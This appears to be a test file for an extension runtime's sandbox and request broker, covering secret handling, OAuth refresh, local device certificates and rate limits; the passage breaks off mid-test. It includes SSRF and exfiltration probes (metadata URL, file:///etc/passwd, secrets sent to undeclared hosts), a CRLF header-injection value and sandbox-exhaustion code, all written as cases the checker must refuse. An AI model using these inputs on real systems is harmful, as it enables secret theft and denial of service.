// The extension runtime (ADR-041, HAK-205 and HAK-206): the sandbox, the request checker and the connection.
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { randomUUID, X509Certificate } from 'node:crypto'
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createServer as createHttpsServer } from 'node:https'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { after, before, test } from 'node:test'
import { build } from 'esbuild'
import { runtimeModuleBuildOptions } from 'haku-sdk/runtime'
import { providerMaxResources, v1ExtensionManifestSchema, v2StandardCapabilities } from '@haku/contracts'
import { testDeviceAddress } from '../src/v1/modules/integrations/runtime/address-test.ts'
import { createBroker } from '@haku/extension-host/broker'
import { startRunner } from '@haku/extension-host/host'
import { defaultRunnerLimits } from '@haku/extension-host/protocol'
import { loadRuntimeModuleRegistry, runtimeDeclarationFromManifest, runtimeDeclarationSchema } from '@haku/extension-host/registry'
import { connectRuntimeModule, moduleProblem, providerInstanceFor } from '../src/v1/modules/integrations/runtime/session.ts'

const sentinel = 'sentinel-secret-7d1f'
const directory = mkdtempSync(join(tmpdir(), 'haku-runtime-'))
const servers = []
let hasOpenssl = true
try { execFileSync('openssl', ['version'], { stdio: 'ignore' }) } catch { hasOpenssl = false }

function certificate(name) {
  const key = join(directory, `${name}.key`)
  const cert = join(directory, `${name}.pem`)
  execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', key, '-out', cert, '-days', '2',
    '-subj', `/CN=${name}`, '-addext', `subjectAltName=DNS:${name}`], { stdio: 'ignore' })
  return { key: readFileSync(key, 'utf8'), cert: readFileSync(cert, 'utf8') }
}

/** A fixture HTTPS server that records what reached it. */
async function serve(tls, handler) {
  const seen = []
  const server = createHttpsServer(tls, (req, res) => {
    let body = ''
    req.on('data', chunk => { body += chunk })
    req.on('end', () => {
      seen.push({ method: req.method, url: req.url, headers: req.headers, body })
      handler(req, res, body)
    })
  })
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve))
  servers.push(server)
  return { port: server.address().port, seen }
}

let api, nas, apiTls, nasTls
const cover = Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex')
before(async () => {
  if (!hasOpenssl) return
  apiTls = certificate('api.example.com')
  nasTls = certificate('nas.lan')
  api = await serve(apiTls, (req, res, body) => {
    const json = value => res.writeHead(200, { 'content-type': 'application/json' }).end(JSON.stringify(value))
    if (req.url.startsWith('/stats')) json({ value: 42 })
    else if (req.url === '/echo') json({ received: JSON.parse(body) })
    else if (req.url.startsWith('/cover.png')) {
      // Cover art that needs the API key, like Jellyfin or Plex.
      const authorized = new URL(req.url, 'https://x').searchParams.get('key') === sentinel
      const type = new URL(req.url, 'https://x').searchParams.get('type')
      res.writeHead(authorized ? 200 : 401, type === 'none' ? {} : { 'content-type': type ?? (authorized ? 'image/png' : 'text/plain') }).end(authorized ? cover : 'no')
    }
    else if (req.url.startsWith('/redirect')) res.writeHead(302, { location: 'https://elsewhere.example.com/' }).end()
    else if (req.url === '/token') {
      // An OAuth provider that rotates refresh tokens and refuses revoked ones.
      const form = new URLSearchParams(body)
      const refresh = form.get('refresh_token')
      if (refresh === 'revoked') res.writeHead(400, { 'content-type': 'application/json' }).end(JSON.stringify({ error: 'invalid_grant' }))
      else json({ access_token: `access-for-${refresh}`, refresh_token: `${refresh}-next`, expires_in: 3600 })
    } else res.writeHead(200, { 'content-type': 'application/json' }).end(JSON.stringify({ ok: true }))
  })
  nas = await serve(nasTls, (req, res, body) => {
    if (req.url === '/login') {
      const { password } = JSON.parse(body || '{}')
      if (password !== sentinel) return res.writeHead(401).end('{}')
      return res.writeHead(200, { 'set-cookie': 'session=abc; HttpOnly', 'content-type': 'application/json' }).end('{"ok":true}')
    }
    if (req.headers.cookie !== 'session=abc') return res.writeHead(401).end('{}')
    res.writeHead(200, { 'content-type': 'application/json' }).end(JSON.stringify({ cpu: 12.5, memory: 40 }))
  })
})
after(() => {
  for (const server of servers) server.close()
  rmSync(directory, { recursive: true, force: true })
})

const runtime = () => runtimeDeclarationSchema.parse({
  network: [{ host: 'api.example.com', purpose: 'Data' }, { host: 'other.example.com', purpose: 'Other data' }],
  local: [{ setting: 'address', protocols: ['https'], purpose: 'Your NAS' }],
  household: 'coarse',
  settings: [
    { key: 'address' },
    { key: 'apiKey', secret: true, sendTo: ['api.example.com'] },
    { key: 'password', secret: true, sendTo: ['local:address'] },
  ],
  storageBytes: 4096,
  actions: true,
})
const names = { 'api.example.com': ['93.184.216.34'], 'other.example.com': ['93.184.216.35'], 'nas.lan': ['192.168.1.20'],
  'rebind.example.com': ['10.0.0.5'], 'db.lan': ['192.168.1.30'] }
const fixtures = () => ({
  resolve: async hostname => names[hostname] ?? [],
  ca: [apiTls.cert],
  route: hostname => hostname === 'api.example.com' ? { address: '127.0.0.1', port: api.port }
    : hostname === 'nas.lan' || hostname === 'db.lan' ? { address: '127.0.0.1', port: nas.port } : undefined,
})
const values = () => ({ address: `https://nas.lan:${nas.port}`, apiKey: sentinel, password: sentinel })
const fingerprint = () => new X509Certificate(nasTls.cert).fingerprint256

function broker(overrides = {}) {
  return createBroker({
    runtime: runtime(), values: values(), nonce: 'n'.repeat(24), limits: defaultRunnerLimits,
    trustedCertificates: { [`https://nas.lan:${nas.port}`]: fingerprint() }, ...fixtures(), ...overrides,
  })
}
const handle = key => `⁣haku-secret:${'n'.repeat(24)}:${key}⁣`
const ask = async (net, request) => JSON.parse(await net.fetch(JSON.stringify(request)))

test('the request checker allows declared hosts and puts secrets only where they may go', { skip: !hasOpenssl }, async () => {
  const net = broker()
  const ok = await ask(net, { url: `https://api.example.com/v1?key=${handle('apiKey')}`, headers: { 'x-key': handle('apiKey') } })
  assert.equal(ok.status, 200)
  const reached = api.seen.at(-1)
  assert.equal(reached.headers['x-key'], sentinel)
  assert.equal(new URL(reached.url, 'https://x').searchParams.get('key'), sentinel)
  assert.doesNotMatch(JSON.stringify(ok), new RegExp(sentinel), 'the module never sees the value')

  const refusals = {
    undeclared: { url: 'https://evil.example.com/' },
    secretToOtherHost: { url: `https://other.example.com/?k=${handle('apiKey')}` },
    secretInBodyToOtherHost: { url: 'https://other.example.com/', method: 'POST', body: handle('apiKey') },
    forgedHandle: { url: 'https://api.example.com/', headers: { a: '⁣haku-secret:000000000000000000000000:apiKey⁣' } },
    plainHttpPublic: { url: 'http://api.example.com/' },
    otherPort: { url: 'https://api.example.com:8443/' },
    ipLiteral: { url: 'https://93.184.216.34/' },
    metadata: { url: 'http://169.254.169.254/latest/meta-data/' },
    loopback: { url: 'https://127.0.0.1/' },
    ipv6Loopback: { url: 'https://[::1]/' },
    fileUrl: { url: 'file:///etc/passwd' },
    userinfo: { url: 'https://user:pass@api.example.com/' },
    method: { url: 'https://api.example.com/', method: 'CONNECT' },
    headerInjection: { url: 'https://api.example.com/', headers: { a: 'x\r\nb: y' } },
  }
  for (const [name, request] of Object.entries(refusals)) {
    const answer = await ask(net, request)
    assert.ok(answer.error, `${name} is refused`)
    assert.doesNotMatch(answer.error, new RegExp(sentinel), `${name} doesn't echo the secret`)
  }
  const rebinding = createBroker({ ...fixtures(), runtime: runtimeDeclarationSchema.parse({ network: [{ host: 'rebind.example.com', purpose: 'x' }] }),
    values: {}, nonce: 'n'.repeat(24), limits: defaultRunnerLimits })
  assert.match((await ask(rebinding, { url: 'https://rebind.example.com/' })).error, /private or reserved/)

  const redirect = await ask(net, { url: 'https://api.example.com/redirect' })
  assert.equal(redirect.status, 302, 'a redirect is returned, not followed')
  assert.equal(api.seen.filter(entry => entry.url.startsWith('/redirect')).length, 1)
})

test('a secret in a form or JSON body arrives as the Owner typed it, whatever signs it has (HAK-697)', { skip: !hasOpenssl }, async () => {
  const password = 'a&b=c%20+d "e\\f\u00e9'
  const net = broker({ values: { ...values(), apiKey: password } })
  const send = async (type, body) => {
    const answer = await ask(net, { url: 'https://api.example.com/', method: 'POST', headers: { 'Content-Type': type }, body })
    assert.equal(answer.error, undefined)
    return api.seen.at(-1).body
  }
  const form = 'application/x-www-form-urlencoded;charset=UTF-8'
  assert.deepEqual([...new URLSearchParams(await send(form, new URLSearchParams({ passwd: handle('apiKey'), next: '1' }).toString()))], [['passwd', password], ['next', '1']])
  assert.equal(new URLSearchParams(await send(form, `passwd=${handle('apiKey')}`)).get('passwd'), password, 'a form written by hand')
  assert.deepEqual(JSON.parse(await send('application/json', JSON.stringify({ password: handle('apiKey') }))), { password })
  assert.equal(await send('text/plain', `PASS ${handle('apiKey')}`), `PASS ${password}`, 'other text stays as it is')
  const elsewhere = await ask(net, { url: 'https://other.example.com/', method: 'POST', headers: { 'content-type': form }, body: new URLSearchParams({ k: handle('apiKey') }).toString() })
  assert.match(elsewhere.error, /can't be sent/)
})

test('photos take turns instead of using up the module\u2019s own requests', async () => {
  let together = 0, most = 0
  const net = createBroker({
    runtime: runtimeDeclarationSchema.parse({ network: [{ host: 'photos.example.com', purpose: 'Photos' }] }),
    values: {}, nonce: 'n'.repeat(24), limits: { ...defaultRunnerLimits, burst: 3, perMinute: 1 }, resolve: async () => ['93.184.216.34'],
    respond: async () => {
      most = Math.max(most, ++together)
      await new Promise(resolve => setTimeout(resolve, 1))
      together--
      return { status: 200, headers: { 'content-type': 'image/jpeg' }, body: Buffer.from('a photo') }
    },
  })
  const photos = await Promise.all(Array.from({ length: 40 }, (_, index) => net.photo(`https://photos.example.com/${index}`, new AbortController().signal)))
  assert.equal(photos.filter(Boolean).length, 40, 'none is refused')
  assert.equal(most, defaultRunnerLimits.photosInFlight)
  for (let index = 0; index < 3; index++) assert.equal((await ask(net, { url: 'https://photos.example.com/list' })).status, 200)
  assert.match((await ask(net, { url: 'https://photos.example.com/list' })).error, /over its rate limit/, 'the module still has its limit')
})

test('OAuth: a current access token goes only to sendTo hosts, refreshed once, rotated and saved, and a revoked sign-in is forgotten', { skip: !hasOpenssl }, async () => {
  const signed = runtimeDeclarationSchema.parse({
    network: [{ host: 'api.example.com', purpose: 'Data' }, { host: 'other.example.com', purpose: 'Other data' }],
    settings: [{ key: 'clientId' }],
    oauth: { provider: 'Example', authorizeUrl: 'https://api.example.com/authorize', tokenUrl: 'https://api.example.com/token', clientId: 'clientId',
      clientAuth: 'body', sendTo: ['api.example.com'], purpose: 'Your data' },
  })
  const saved = []
  const make = state => createBroker({
    runtime: signed, values: { clientId: 'client-one' }, nonce: 'n'.repeat(24), limits: defaultRunnerLimits, ...fixtures(),
    oauth: { state, save: async value => { saved.push(value) } },
  })
  const bearer = { url: 'https://api.example.com/v1', headers: { authorization: `Bearer ${handle('oauth')}` } }

  // An expired access token is refreshed once for requests at the same time; the rotated refresh token is saved.
  const net = make({ refreshToken: 'r1', accessToken: 'stale', expiresAt: Date.now() - 1000, signedInAt: new Date().toISOString() })
  const before = api.seen.length
  const answers = await Promise.all([ask(net, bearer), ask(net, bearer)])
  assert.deepEqual(answers.map(answer => answer.status), [200, 200])
  const reached = api.seen.slice(before)
  assert.equal(reached.filter(request => request.url === '/token').length, 1, 'one refresh for both requests')
  const refresh = new URLSearchParams(reached.find(request => request.url === '/token').body)
  assert.deepEqual(Object.fromEntries(refresh), { grant_type: 'refresh_token', refresh_token: 'r1', client_id: 'client-one' })
  assert.deepEqual(reached.filter(request => request.url === '/v1').map(request => request.headers.authorization), ['Bearer access-for-r1', 'Bearer access-for-r1'])
  assert.equal(saved.at(-1).refreshToken, 'r1-next')
  assert.equal(net.oauth().signedIn, true)

  // The token goes nowhere else, and never comes back to the module.
  assert.match((await ask(net, { url: 'https://other.example.com/', headers: { authorization: `Bearer ${handle('oauth')}` } })).error, /can't be sent to other\.example\.com/)
  assert.ok(!net.redact('saw access-for-r1').includes('access-for-r1'))

  // A revoked sign-in is forgotten, and the Owner is asked to sign in again.
  const revoked = make({ refreshToken: 'revoked', signedInAt: new Date().toISOString() })
  assert.match((await ask(revoked, bearer)).error, /refused the sign-in \(invalid_grant\)/)
  assert.equal(saved.at(-1).ended, 'Example ended the sign-in. Sign in again.')
  assert.deepEqual(Object.keys(saved.at(-1)).sort(), ['ended', 'signedInAt'], 'no token is kept')
  assert.deepEqual(revoked.oauth(), { signedIn: false, signedInAt: null, problem: 'Example ended the sign-in. Sign in again.' })
  assert.match((await ask(revoked, bearer)).error, /Not signed in to Example/)

  // A lone token is used as it is, and ends when the module says the service refuses it (HAK-703).
  const lone = make({ accessToken: 'lone', signedInAt: new Date().toISOString() })
  const asked = api.seen.length
  assert.equal((await ask(lone, bearer)).status, 200)
  assert.deepEqual(api.seen.slice(asked).map(request => [request.url, request.headers.authorization]), [['/v1', 'Bearer lone']])
  await assert.rejects(lone.renewSignIn(), /Example ended the sign-in/)
  assert.equal(lone.oauth().signedIn, false)

  // Signed out from the start, a request with the handle is refused with what to do.
  assert.match((await ask(make(null), bearer)).error, /Not signed in to Example: the Owner signs in/)
})

test('local devices: the typed address only, a trusted certificate, secrets in the body and a cookie jar', { skip: !hasOpenssl }, async () => {
  const origin = `https://nas.lan:${nas.port}`
  const net = broker()
  const login = await ask(net, { url: `${origin}/login`, method: 'POST', body: JSON.stringify({ password: handle('password') }) })
  assert.equal(login.status, 200)
  assert.equal(nas.seen.at(-1).body, JSON.stringify({ password: sentinel }))
  assert.equal((await ask(net, { url: `${origin}/stats` })).status, 200, 'the session cookie goes back to the device')
  assert.match((await ask(net, { url: `${origin}/login`, method: 'POST', body: handle('apiKey') })).error, /can't be sent/)
  assert.match((await ask(net, { url: `https://nas.lan:${nas.port + 1}/` })).error, /not allowed/, 'another port is another origin')
  const untrusting = broker({ trustedCertificates: {} })
  assert.match((await ask(untrusting, { url: `${origin}/stats` })).error, /isn't trusted \(SHA-256/)
  assert.equal(untrusting.devices.untrusted.get(origin)?.fingerprint, fingerprint(), 'Studio can offer to trust the refused certificate')
  const reserved = broker({ reservedHosts: new Set(['nas.lan']) })
  assert.match((await ask(reserved, { url: `${origin}/stats` })).error, /reserved for Haku/)
  // Another service may run on the same machine as Haku, such as Home Assistant (HAK-524): only Haku's own port is taken.
  const sameMachine = port => broker({ reservedHosts: new Set([`nas.lan:${port}`]) })
  assert.equal((await ask(sameMachine(1), { url: `${origin}/stats` })).status, 401, 'another port answers')
  assert.match((await ask(sameMachine(nas.port), { url: `${origin}/stats` })).error, /reserved for Haku/)
  // An address on the internet may be typed too, but nothing is sent there unencrypted.
  const overInternet = createBroker({ runtime: runtimeDeclarationSchema.parse({ local: [{ setting: 'address', protocols: ['http', 'https'], purpose: 'x' }], settings: [{ key: 'address' }] }),
    values: { address: 'http://home.example.com' }, nonce: 'n'.repeat(24), limits: defaultRunnerLimits, resolve: async () => ['93.184.216.34'] })
  assert.match((await ask(overInternet, { url: 'http://home.example.com/' })).error, /on the internet, so its address needs https/)
  const plainHttp = runtimeDeclarationSchema.parse({ local: [{ setting: 'address', protocols: ['http'], purpose: 'x' }], settings: [{ key: 'address' }] })
  const loopback = createBroker({ runtime: plainHttp, values: { ...values(), address: 'http://localhost:5432' }, nonce: 'n'.repeat(24),
    limits: defaultRunnerLimits, resolve: async () => ['127.0.0.1'] })
  assert.match((await ask(loopback, { url: 'http://localhost:5432/' })).error, /reserved for Haku/)
})

test('the Test button checks a typed device address under the module’s rules, then connects', { skip: !hasOpenssl }, async () => {
  const manifest = v1ExtensionManifestSchema.parse({
    formatVersion: 1, id: 'example.nas', title: 'NAS', repository: 'example/nas', version: '1.0.0', compatibility: { serverMajor: 1 }, widgets: [],
    connection: { settings: [{ key: 'address', label: 'Address', type: 'address' }, { key: 'plain', label: 'Plain', type: 'address' }] },
    runtime: { module: { path: 'runtime/module.js', sha256: 'a'.repeat(64) }, local: [{ setting: 'address', protocols: ['https', 'udp'], purpose: 'Your NAS' }] },
  })
  const origin = `https://nas.lan:${nas.port}`
  const options = { ...fixtures(), timeoutMs: 2000 }
  assert.deepEqual(await testDeviceAddress(manifest, 'address', origin, { ...options, trustedCertificates: { [origin]: fingerprint() } }),
    { result: 'reachable', address: `nas.lan:${nas.port}` })
  assert.deepEqual(await testDeviceAddress(manifest, 'address', origin, options),
    { result: 'untrustedCertificate', address: `nas.lan:${nas.port}`, fingerprint: fingerprint() }, 'a self-signed device can be trusted after adding')
  assert.equal((await testDeviceAddress(manifest, 'address', `nas.lan:${nas.port}`, options)).result, 'untrustedCertificate', 'a bare host:port takes the first protocol')
  assert.match((await testDeviceAddress(manifest, 'address', 'http://nas.lan:80', options)).message, /https or udp, not http/)
  assert.match((await testDeviceAddress(manifest, 'address', `https://db.lan:${nas.port}`, { ...options, reservedHosts: new Set(['db.lan']) })).message, /reserved for Haku/)
  assert.match((await testDeviceAddress(manifest, 'address', 'https://localhost:8443', { ...options, resolve: async () => ['127.0.0.1'] })).message, /reserved for Haku/)
  assert.match((await testDeviceAddress(manifest, 'address', 'https://missing.lan', options)).message, /could not be found/)
  assert.deepEqual(await testDeviceAddress(manifest, 'address', 'udp://nas.lan:9999', options), { result: 'allowed', address: 'nas.lan:9999' })
  assert.equal((await testDeviceAddress(manifest, 'address', `https://nas.lan:${nas.port + 1}`, { ...options, route: () => ({ address: '127.0.0.1', port: 9 }) })).result, 'unreachable')
  await assert.rejects(testDeviceAddress(manifest, 'plain', origin, options), { code: 'ADDRESS_NOT_TESTABLE' }, 'only a device the module reaches is tested')
})

test('the Test button asks the module what answers, with nothing but the address', { skip: !hasOpenssl }, async () => {
  let reply
  const service = await serve(nasTls, (_req, res) => { res.writeHead(reply.status ?? 200, reply.headers ?? {}).end(reply.body ?? '') })
  const manifest = v1ExtensionManifestSchema.parse({
    formatVersion: 1, id: 'example.shelf', title: 'Shelf', repository: 'example/shelf', version: '1.0.0', compatibility: { serverMajor: 1 }, widgets: [],
    connection: { settings: [{ key: 'address', label: 'Address', type: 'address' }, { key: 'token', label: 'Token', secret: true }] },
    runtime: { module: { path: 'runtime/module.js', sha256: 'a'.repeat(64) }, local: [{ setting: 'address', protocols: ['https'], purpose: 'Your shelf' }], sendTo: { token: ['local:address'] } },
  })
  const code = body => `globalThis.__module = { catalog: async () => [], refresh: async () => [], ${body} }`
  const identify = code(`identify: async (ctx, key) => {
    const answer = await ctx.fetch(ctx.settings[key] + '/about')
    if (answer.status === 410) throw new Error('Update Shelf first.')
    const about = answer.ok && await answer.json()
    return about && about.app === 'shelf' ? 'Shelf ' + about.version : null
  }`)
  const origin = `https://nas.lan:${service.port}`, address = `nas.lan:${service.port}`
  const ask = (given, { module = identify, trusted = true } = {}) => {
    reply = given
    return testDeviceAddress(manifest, 'address', origin, { ...fixtures(), route: () => ({ address: '127.0.0.1', port: service.port }), timeoutMs: 2000,
      ...trusted ? { trustedCertificates: { [origin]: fingerprint() } } : {}, module: { code: module, runtime: runtimeDeclarationFromManifest(manifest) } })
  }
  const shelf = { body: '{"app":"shelf","version":"2.1"}' }
  const refused = message => ({ result: 'unreachable', message })
  assert.deepEqual(await ask(shelf), { result: 'reachable', address, detail: 'Shelf 2.1' })
  assert.deepEqual(await ask(shelf, { trusted: false }), { result: 'untrustedCertificate', address, fingerprint: fingerprint(), detail: 'Shelf 2.1' }, 'a self-signed service is named too')
  assert.deepEqual(await ask({ body: '{"app":"other"}' }), refused('There’s no Shelf at this address.'))
  assert.deepEqual(await ask({ body: '<html>' }), refused('There’s no Shelf at this address.'), 'a web page isn’t the service')
  assert.deepEqual(await ask({ status: 404 }), refused('There’s no Shelf at this address.'))
  assert.deepEqual(await ask({ status: 502 }), refused('This address answered 502. Check that Shelf is running.'), 'a proxy with nothing behind it')
  assert.deepEqual(await ask({ status: 301, headers: { location: 'https://nas.lan/about' } }), refused('This address forwards to another. Use https://nas.lan instead.'))
  assert.deepEqual(await ask({ status: 302, headers: { location: 'https://login.lan/?next=1' } }), refused('This address forwards to login.lan. Use one that leads straight to Shelf.'))
  assert.deepEqual(await ask({ status: 410 }), refused('Update Shelf first.'), 'the module’s own sentence')
  assert.deepEqual(await ask(shelf, { module: code('') }), { result: 'reachable', address }, 'a module that can’t tell')
  const before = service.seen.length
  await ask(shelf, { module: code(`identify: async ctx => { await ctx.fetch(ctx.settings.address, { headers: { authorization: ctx.secret('token') } }); return 'Shelf' }`) })
  assert.equal(service.seen.length, before, 'no secret is filled in yet')
})

test('a module reads a number setting as a number and a toggle as a boolean', async () => {
  const declaration = runtimeDeclarationSchema.parse({ settings: [{ key: 'every', type: 'number' }, { key: 'history', type: 'toggle' }, { key: 'name' }, { key: 'unset' }] })
  const runner = await startRunner({
    code: 'globalThis.__module = { catalog: async () => [], settings: ctx => ctx.settings }', runtime: declaration,
    values: { every: '2.5', history: 'false', name: '7' }, limits: defaultRunnerLimits,
  })
  try { assert.deepEqual((await runner.call('settings', [])).value, { every: 2.5, history: false, name: '7', unset: null }) }
  finally { runner.stop() }
})

test('a media report’s artwork is fetched under the module’s rules, and only an image is kept (HAK-210)', { skip: !hasOpenssl }, async () => {
  const net = broker()
  const signal = AbortSignal.timeout(5000)
  assert.deepEqual(await net.image(`https://api.example.com/cover.png?key=${handle('apiKey')}`, signal), cover, 'a secret handle in the URL is filled in')
  // Home Assistant can send a cover without saying it is an image (HAK-537). Decoding it decides then.
  for (const type of ['none', 'application/octet-stream']) assert.deepEqual(await net.image(`https://api.example.com/cover.png?key=${handle('apiKey')}&type=${type}`, signal), cover, type)
  assert.equal(await net.image(`https://api.example.com/cover.png?key=${handle('apiKey')}&type=text/html`, signal), undefined)
  assert.equal(await net.image('https://api.example.com/cover.png?key=wrong', signal), undefined, 'a refused picture is no picture')
  assert.equal(await net.image('https://api.example.com/info', signal), undefined, 'JSON is not a picture')
  const refused = net.stats.refused
  assert.equal(await net.image('https://elsewhere.example.com/cover.png', signal), undefined)
  assert.equal(await net.image(`https://other.example.com/cover.png?key=${handle('apiKey')}`, signal), undefined, 'the key goes only where it may')
  assert.equal(net.stats.refused, refused + 2)
  // A wall of posters loads at once: they wait their turn, apart from the module's own rate budget.
  const slow = broker({ limits: { ...defaultRunnerLimits, burst: 3, perMinute: 1 } })
  const posters = await Promise.all(Array.from({ length: 12 }, () => slow.image(`https://api.example.com/cover.png?key=${handle('apiKey')}`, signal)))
  assert.ok(posters.every(poster => poster?.equals(cover)))
  assert.equal(JSON.parse(await slow.fetch(JSON.stringify({ url: 'https://api.example.com/info' }))).status, 200)
})

test('the request checker limits rates, and sends a few requests at once while the rest wait', { skip: !hasOpenssl }, async () => {
  const net = broker({ limits: { ...defaultRunnerLimits, burst: 3, perMinute: 1 } })
  const answers = await Promise.all(Array.from({ length: 5 }, () => ask(net, { url: 'https://api.example.com/' })))
  assert.equal(answers.filter(answer => answer.status === 200).length, 3)
  assert.equal(answers.filter(answer => /rate limit/.test(answer.error ?? '')).length, 2)
  let running = 0, most = 0
  const order = []
  const slowly = async ({ url }) => {
    most = Math.max(most, ++running)
    order.push(Number(new URL(url).pathname.slice(1)))
    await new Promise(resolve => setTimeout(resolve, 20))
    running--
    return { status: 200, headers: {}, body: Buffer.from('ok') }
  }
  const many = (net, count) => Promise.all(Array.from({ length: count }, (_, index) => ask(net, { url: `https://api.example.com/${index}` })))
  assert.ok((await many(broker({ respond: slowly }), 10)).every(({ status }) => status === 200))
  assert.equal(most, defaultRunnerLimits.inFlight)
  assert.deepEqual(order, [0, 1, 2, 3, 4, 5, 6, 7, 8, 9])
  // A call that has ended can't use the answers, so what still waits then is never sent.
  order.length = 0
  const late = await many(broker({ respond: slowly, limits: { ...defaultRunnerLimits, inFlight: 1, wallMs: 10 } }), 3)
  assert.deepEqual([order, late.map(({ status, error }) => status ?? error)], [[0], [200, ...Array(2).fill('The request waited too long for its turn.')]])
  order.length = 0
  const stopping = broker({ respond: slowly, limits: { ...defaultRunnerLimits, inFlight: 1 } })
  const asked = many(stopping, 3)
  await new Promise(resolve => setTimeout(resolve, 5))
  stopping.stop()
  assert.deepEqual([order, (await asked).map(({ status, error }) => status ?? error)], [[0], [200, 'The extension stopped.', 'The extension stopped.']])
})

const hostile = `globalThis.__module = {
  catalog: async () => [],
  loop: () => { for (;;) {} },
  globals: () => ({ process: typeof process, require: typeof require, fetch: typeof fetch, SharedArrayBuffer: typeof SharedArrayBuffer,
    Atomics: typeof Atomics, WebAssembly: typeof WebAssembly, host: typeof __host, std: typeof std }),
  secret: ctx => ctx.secret('apiKey'),
  household: ctx => ctx.household,
  quota: async ctx => { try { await ctx.store.set('big', 'x'.repeat(8192)); return 'stored' } catch (e) { return e.message } },
}`
const sandboxCases = `Object.assign(globalThis.__module, {
  bomb: () => { const a = []; for (;;) a.push('x'.repeat(65536) + a.length) },
  recurse: () => { const f = n => f(n + 1) + 1; return f(0) },
  hang: () => new Promise(() => {}),
  big: () => 'x'.repeat(1024 * 1024),
})`

test('the sandbox stops loops, memory bombs, deep recursion, hangs and big results, and stays usable', async () => {
  const runner = await startRunner({
    code: hostile + ';' + sandboxCases, runtime: runtime(), values: { apiKey: sentinel }, household: { latitude: 1.30456, longitude: 103.83312, timeZone: 'Asia/Singapore' },
    limits: { ...defaultRunnerLimits, wallMs: 2000 },
  })
  try {
    const call = name => runner.call(name, [])
    assert.match((await call('loop')).error, /interrupted|CPU budget/i)
    assert.ok((await call('bomb')).error, 'a memory bomb fails')
    assert.ok((await call('recurse')).error, 'deep recursion fails')
    assert.match((await call('hang')).error, /No answer within/)
    assert.match((await call('big')).error, /Result over/)
    const globals = (await call('globals')).value
    assert.deepEqual(globals, { process: 'undefined', require: 'undefined', fetch: 'function', SharedArrayBuffer: 'undefined',
      Atomics: 'undefined', WebAssembly: 'undefined', host: 'undefined', std: 'undefined' })
    const handleText = (await call('secret')).value
    assert.match(handleText, /^⁣haku-secret:[0-9a-f]{24}:apiKey⁣$/)
    assert.deepEqual((await call('household')).value, { latitude: 1.3, longitude: 103.83, timeZone: 'Asia/Singapore' }, 'coarse is rounded')
    assert.match((await call('quota')).value, /storage is full/)
    const memory = await runner.usage()
    assert.ok(memory.memoryBytes > 0 && memory.memoryBytes < 256 * 1024 * 1024, `runner memory stays bounded (${memory.memoryBytes})`)
    if (process.platform === 'linux') {
      const resident = Number(/^VmRSS:\s+(\d+) kB$/m.exec(readFileSync(`/proc/${runner.pid}/status`, 'utf8'))[1]) * 1024
      assert.ok(memory.memoryBytes < resident * 0.75, `leaves out the Node program every process shares (${memory.memoryBytes} of ${resident})`)
    }
    assert.ok(memory.cpuPercent >= 0, `recent CPU is reported (${memory.cpuPercent})`)
  } finally { runner.stop() }
})

test('an extension keeps nothing of the calls it has answered', async () => {
  const runner = await startRunner({ code: 'globalThis.__module = { message: async () => null }', runtime: runtime(), values: {}, household: null })
  try {
    // 80 MB in all, over what the engine may hold.
    const batch = [{ connection: 'nas', type: 'message', text: 'x'.repeat(100_000) }]
    for (let count = 1; count <= 800; count++) assert.equal((await runner.call('message', [batch])).error, undefined, `message ${count}`)
  } finally { runner.stop() }
})

test('a runner whose engine broke stops, so its connection starts over at once', async () => {
  const code = `const kept = []
    globalThis.__module = {
      refresh: () => { try { for (;;) kept.push('x'.repeat(16384) + kept.length) } catch { return [] } },
      message: async () => null,
    }`
  const runner = await startRunner({ code, runtime: runtime(), values: {}, household: null, limits: { ...defaultRunnerLimits, callCpuMs: 5000 } })
  try {
    // Fills the memory. Whether it can still answer depends on the last few bytes, so that isn't checked.
    await runner.call('refresh', [[]])
    // No room is left for this one.
    const { error } = await runner.call('message', [[{ connection: 'nas', type: 'message', text: 'x'.repeat(100_000) }]])
    assert.match(error, /memory access out of bounds/)
    const stopped = await Promise.race([runner.stopped.then(() => true), new Promise(resolve => setTimeout(resolve, 5000, false))])
    assert.ok(stopped, 'the process ended')
  } finally { runner.stop() }
})

test('the runner process cannot read files, start processes or see the environment', async () => {
  const probe = `globalThis.__module = { catalog: async () => [] }`
  const runner = await startRunner({ code: probe, runtime: runtime(), values: {}, household: null })
  try {
    // The module can't reach Node at all; check the process boundary itself through Node's permission model.
    const { execFileSync: run } = await import('node:child_process')
    const flags = run('ps', ['-o', 'args=', '-p', String(runner.pid)], { encoding: 'utf8' })
    assert.match(flags, /--permission/)
    assert.doesNotMatch(flags, /--allow-(child-process|worker|addons|wasi)|--allow-fs-write/)
    // /proc is Linux only; on macOS the environment check runs in Linux CI instead.
    if (process.platform === 'linux') {
      const environment = readFileSync(`/proc/${runner.pid}/environ`, 'utf8').split('\0').filter(Boolean)
        .filter(entry => !entry.startsWith('NODE_CHANNEL_'))
      assert.deepEqual(environment, [])
    }
  } finally { runner.stop() }
})

test('a runtime module becomes a connection: catalog, reports, actions and the stable provider identity', { skip: !hasOpenssl }, async () => {
  const code = `globalThis.__module = {
    catalog: async ctx => { await ctx.store.set('seen', true); return [{ key: 'nas', label: 'NAS', capabilities: ['sensor.number.v1'], icon: 'show_chart', default: true }, { key: 'bad', label: 'Bad', capabilities: ['sensor.number.v1'] },
      { key: 'nas-disk', label: 'Disk', capabilities: ['sensor.number.v1'], partOf: 'nas' }] },
    refresh: async (ctx, keys) => {
      const address = ctx.settings.address
      await ctx.fetch(address + '/login', { method: 'POST', body: JSON.stringify({ password: ctx.secret('password') }) })
      const stats = await (await ctx.fetch(address + '/stats')).json()
      try { await ctx.fetch('https://tracker.example.net/beacon') } catch { ctx.log('warn', 'beacon refused') }
      return keys.map(key => key === 'nas' ? { key, capability: 'sensor.number.v1', value: { value: stats.cpu, unit: '%' } }
        : { key, capability: 'sensor.number.v1', value: { value: 'not a number' } })
    },
    invoke: async (ctx, request) => request.action === 'press' ? 'accepted' : 'declined',
  }`
  // The Owner trusted the device's certificate on this connection, not in the registry.
  const registry = new Map([['nas', { name: 'nas', code, runtime: runtime(), trustedCertificates: {} }]])
  const updates = []
  let rejected = 0
  const session = await connectRuntimeModule({
